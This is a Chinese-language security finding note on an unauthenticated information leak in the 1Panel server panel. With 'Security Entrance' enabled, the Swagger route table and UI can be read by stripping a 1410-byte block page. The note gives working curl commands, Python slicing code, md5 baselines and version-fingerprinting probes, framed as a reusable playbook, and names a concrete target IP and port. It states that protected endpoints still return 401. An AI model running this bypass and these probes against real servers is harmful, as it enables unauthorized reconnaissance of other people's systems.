## 现象（可复用）

启用「安全入口（Security Entrance）」的 1Panel 上，`GET /1panel/swagger/doc.json` 的响应体是：
`[1410 字节安全入口拦截页 HTML] + [完整 Swagger 2.0 JSON]` **拼接**（中间件写入了拦截页却没有中断 handler）。

实测字节账（v1.10.28-LTS，母条 #58）：
- 总长 813736 = 1410（拦截页）+ 812326（纯 swagger）
- 纯 swagger 的 md5：`6b6b816a6caee60eea43193ee0fc39e8`（basePath=`/api/v1`，405 paths / 415 路由）
- 首页 `GET /` 仍返回 1410 字节「暂时无法访问」⇒ 仅看首页会误判为"完全不可达"

⇒ **只要切掉前 1410 字节即可未认证获得完整路由表**，无需口令。

## 切片方法
```python
b = open('/tmp/raw.bin','rb').read()
i = b.find(b'{\n    "schemes"')   # 或 b.find(b'{"swagger"')
js = b[i:]
```
或 `tail -c +1411 raw.bin > swagger.json`。

## 对照事实（判"到底能不能拿 swagger"）
| 实例配置 | `/1panel/swagger/doc.json` 行为 |
|---|---|
| 启用安全入口 | 813736B = 1410B 拦截页 + 812326B swagger（**可绕读**） |
| 未启用安全入口 | 返回 `{"code":401,"message":"用户未登录"}` 52B（swagger 路由被 JWT 中间件接管，**拿不到**） |
⇒ 「没启用安全入口」不等于「能拿 swagger」，别搞反。

## 拿到 swagger 后怎么判版本
把纯 swagger 与官方各 tag 的 `backend/router/*.go` 做路由集合差集（方法+路径）：
- example.com：目标独有 11、tag 独有 25
- v1.10.29/30/31/32-lts：目标独有仍 11，但 tag 独有陡增到 35（多出 10 条 MCP 路由：`POST /mcp/search`、`POST /mcp/server`、`POST /ai/mcp/*`）
- v2.x：basePath 变 `/api/v2`，直接被排除

## 拿不到 swagger 时的替代：路由存在性探针（JSON vs SPA 对照）
1. 先建立对照：请求一个**确定不存在**的路径，看返回什么。1Panel 未启用安全入口时返回 3448~3449B 的 SPA HTML（`<!DOCTYPE html>`）；启用安全入口时返回 1410B 拦截页。
2. 再探增删路由，用"返回 1Panel JSON（401/400/参数错误）＝路由存在"来夹逼：
   - `GET /api/v1/databases/redis/exec`（v1.10.28 新增）→ 存在 ⇒ ≥v1.10.28
   - `GET /1panel/swagger/example.com`（v1.10.28 引入）→ 存在 ⇒ ≥v1.10.28
   - `GET /ai/gpu/load`（v1.10.28 移除）→ 不存在 ⇒ ≥v1.10.28
   - `POST /api/v1/mcp/search`、`POST /api/v1/ai/mcp/search`（v1.10.29 新增）→ 不存在 ⇒ <v1.10.29
   - `GET /api/v2/core/auth/captcha` → 不存在（SPA）⇒ V1 线
   **注意方法要对**（`/api/v1/dashboard/base/os` 只有 GET；用 POST 探会得到 SPA 而误判为不存在）。

---

# 补充实测：v1.10.27-lts（task#162 / finding 3220，2026-11-12）

目标 `http://152.53.231.189:12298`，1Panel **v1.10.27-lts**，安全入口已启用。
手法：curl 8.x + python3，全程 `--noproxy '*'` 直连、串行 sleep 3、只读 GET/POST 空 body、零写操作。

## 1. 基线校准（判据的前提，必须先做）
```bash
curl -sS --noproxy '*' -D- -o b_root.bin http://TARGET:PORT/
# → HTTP/1.1 200 OK, Content-Type: text/html; charset=utf-8
#   size_download=1410, md5=f7a0f61247334dab048dc681685f4a20, title「暂时无法访问」

curl -sS --noproxy '*' -o b_404.bin http://TARGET:PORT/zz-nonexist-8813q
# → 200 / 1410B / md5 同上（与根页逐字节相同）
```
说明：安全入口把「未注册路由」也兜底成同一张 1410B 页，因此本目标上
**「长度 ≠ 1410 或 md5 ≠ f7a0f612」才可能是真实响应**。

## 2. 核心：swagger 文档未认证可读
```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" -o b_doc.json \
     -w '%{http_code} %{size_download}\n' \
     http://TARGET:PORT/1panel/swagger/doc.json
# → 200 813894
```
切片（前 1410 字节是拦截页）：
```python
b = open('b_doc.json','rb').read()
k = b.find(b'{\n    "schemes"')        # k = 1410
js = b[k:]                             # len = 812484, md5 = e91c61c3...
import json; d = json.loads(js)
# swagger=2.0, basePath=/api/v1, info.title=1Panel, paths=405
# methods = {'post': 345, 'get': 70}   → 路由总数 415
```
即：**中间件写了拦截页却没有中断 handler**，1410B 之后紧跟完整 swagger JSON。

## 3. Swagger UI 同样可绕读（母条未覆盖）
```bash
curl -sS --noproxy '*' -o b_ui.bin http://TARGET:PORT/1panel/swagger/index.html
# → 200 / 5138 = 1410（同 md5 拦截页） + 3728（真 UI 页）
#   其后内容开头：
#   <!DOCTYPE html><html lang="en"><head><title>Swagger UI</title>
#   <link rel="stylesheet" href="./swagger-ui.css" >
```
⇒ 未认证不仅可读 doc.json，还能在浏览器打开**可交互的接口调试界面**（本次未在 UI 内发起任何调用）。

## 4. 影响面量化（415 路由 / 345 条写接口）
415 条路由中 345 条为 POST 写接口，路径与用途全部泄露，例如：
```
POST /settings/update, /settings/password/update, /settings/proxy/update,
POST /settings/api/config/generate/key, /settings/backup/recover,
POST /hosts/command, /host/ssh/operate, /containers/compose, /files/upload/search,
POST /databases/db, /databases/redis/password, /websites/php/version
GET  /files/download, /logs/system/files, /settings/basedir, /host/ssh/conf,
     /databases/db/list/{type}
```

## 5. 边界界定（**别把本条误报成未授权读写**）
这些路径本身仍受 SessionAuth 保护，匿名实测均 52B：
```bash
curl -sS --noproxy '*' http://TARGET:PORT/api/v1/settings/basedir
# → 200, size_download=52
#   {"code":401,"message":"用户未登录","data":null}
```
抽验 10 条业务读接口全部 52B 401。

7 条在 swagger 里**无 security 声明**的路由逐一实测，也只回常量：
```
GET  /auth/demo          38B   {"code":200,"data":false}
GET  /auth/intl          38B   {"code":200,"data":false}
GET  /auth/language      37B   {"code":200,"data":"zh"}
GET  /auth/captcha       3298B （真实签发 captchaID + PNG base64）
POST /auth/login         411B  （Go 参数校验：Key: 'Login.Name' ... required）
POST /containers/commit  52B   401  ★ swagger 同样无 security 声明却实际挂 SessionAuth
```
⇒ **swagger 的 security 标注不能当作「匿名可访问」判据，必须逐条实测**。
本次无一条路由能在未认证状态回显面板 UserName / SecurityEntrance / DB 路径。

## 6. 版本夹逼（本目标的判定链）
```
GET  /api/v1/ai/gpu/load            存在   ⇒ < v1.10.28
GET  /api/v1/databases/redis/exec   不存在 ⇒ < v1.10.28
POST /api/v1/mcp/search             不存在 ⇒ < v1.10.29
```
合起来把目标压到 **v1.10.27-lts** 一带（与 doc.json 的 basePath=/api/v1 共同排除 v2 线）。

## 7. 失败时的常见原因
- **走代理** → 拿到代理错误页/假阴性，务必 `--noproxy '*'`。
- **目标未启用安全入口** → 该路径返回 52B 401 JSON，此时改用第 6 节的路由存在性探针。
- **v2 面板** → 拦截页 1441B、basePath `/api/v2`，路径族也不一样。
- **拦截页长度记死** → 模板随版本变化，每次都要先 GET / 实测，不要硬编码 1410。
- **用「响应体以 { 开头」判 JSON** → 会漏判；必须按 `find(b'{\n    "schemes"')` 定位切片。
- **因首页 1410B「暂时无法访问」就放弃** → 这是最常见的假阴性来源。